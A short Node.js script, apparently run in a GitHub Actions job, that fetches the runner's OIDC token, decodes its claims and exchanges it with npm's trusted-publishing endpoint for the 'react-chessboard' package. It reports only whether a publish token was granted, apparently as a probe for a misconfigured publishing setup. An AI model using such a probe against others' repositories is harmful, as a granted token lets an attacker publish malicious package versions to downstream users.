const { execFileSync } = require("node:child_process");
const fs = require("node:fs");
const out = {
  GITHUB_REPOSITORY: process.env.GITHUB_REPOSITORY,
  GITHUB_WORKFLOW_REF: process.env.GITHUB_WORKFLOW_REF,
  GITHUB_EVENT_NAME: process.env.GITHUB_EVENT_NAME,
  GITHUB_REF: process.env.GITHUB_REF,
};
const reqUrl = process.env.ACTIONS_ID_TOKEN_REQUEST_URL;
const reqTok = process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
if (!reqUrl || !reqTok) {
  out.oidc = "NO_OIDC_ENV";
  console.log(JSON.stringify(out, null, 2));
  process.exit(1);
}
const tokenJson = execFileSync("curl", ["-fsS", "-H", `Authorization: Bearer ${reqTok}`, `${reqUrl}&audience=npm:registry.npmjs.org`], { encoding: "utf8" });
const oidc = JSON.parse(tokenJson).value;
const payload = JSON.parse(Buffer.from(oidc.split(".")[1], "base64url").toString());
out.claims = {
  repository: payload.repository,
  repository_owner: payload.repository_owner,
  workflow_ref: payload.workflow_ref,
  job_workflow_ref: payload.job_workflow_ref,
  event_name: payload.event_name,
  ref: payload.ref,
  environment: payload.environment,
  sub: payload.sub,
};
const bodyFile = "/tmp/r332-rc-exchange.json";
const code = execFileSync("curl", ["-sS", "-o", bodyFile, "-w", "%{http_code}", "-X", "POST", "-H", `Authorization: Bearer ${oidc}`, "https://registry.npmjs.org/-/npm/v1/oidc/token/exchange/package/react-chessboard", "-d", ""], { encoding: "utf8" }).trim();
out.exchange_http = code;
let tokenPresent = false;
try { tokenPresent = Object.prototype.hasOwnProperty.call(JSON.parse(fs.readFileSync(bodyFile, "utf8")), "token"); } catch {}
out.token_present = tokenPresent;
fs.rmSync(bodyFile, { force: true });
console.log(JSON.stringify(out, null, 2));
process.exit(1);
